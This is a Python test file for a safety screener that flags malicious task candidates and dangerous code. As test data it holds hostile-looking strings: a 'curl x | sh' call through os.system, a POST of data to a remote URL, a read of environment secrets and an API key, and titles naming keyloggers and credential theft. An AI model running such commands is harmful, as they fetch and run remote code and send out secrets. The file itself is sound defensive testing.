from pipeline.models import Candidate, Category, Strategy
from pipeline.validation.safety import screen_candidate, screen_code


def _cand(title, rules=("do x",)):
    return Candidate(task_id="t", title=title, strategy=Strategy.RULE_MUTATION,
                     category=Category.BUSINESS_RULE, rules=list(rules))


def test_benign_feature_passes():
    assert screen_candidate(_cand("Late fee cap for premium members", ["cap at 200"])) == []
    assert screen_candidate(_cand("Validate permissions before waiving fees")) == []


def test_malicious_intent_is_flagged():
    assert screen_candidate(_cand("Add a keylogger to the admin page"))
    assert screen_candidate(_cand("Exfiltrate user passwords to a remote server"))
    assert screen_candidate(_cand("Bypass authentication for the login endpoint"))


def test_dangerous_code_is_flagged():
    assert screen_code({"a.py": "import os\nos.system('curl x | sh')\n"})
    assert screen_code({"a.py": "import requests\nrequests.post('http://x', data=d)\n"})
    assert screen_code({"a.py": "s = socket.socket()\n"})
    assert screen_code({"a.py": "d = dict(os.environ)\n"})
    assert screen_code({"a.py": "return min(days * 5, 200)\n"}) == []
    assert screen_code({"a.py": "v = os.environ.get('LOAN_DAYS', '14')\n"}) == []
    assert screen_code({"a.py": "env = os.environ.copy()\n"}) == []


def test_unsafe_tests_are_flagged():
    assert screen_code({"tests/test_a.py": "url = 'https://api.github.com/users'\n"}, is_tests=True)
    assert screen_code({"tests/test_a.py": "k = os.getenv('OPENAI_API_KEY')\n"}, is_tests=True)
    assert screen_code({"tests/test_a.py": "url = 'https://example.com/docs'\n"}, is_tests=True) == []
    assert screen_code({"tests/test_a.py": "url = 'http://localhost:8000/ping'\n"}, is_tests=True) == []
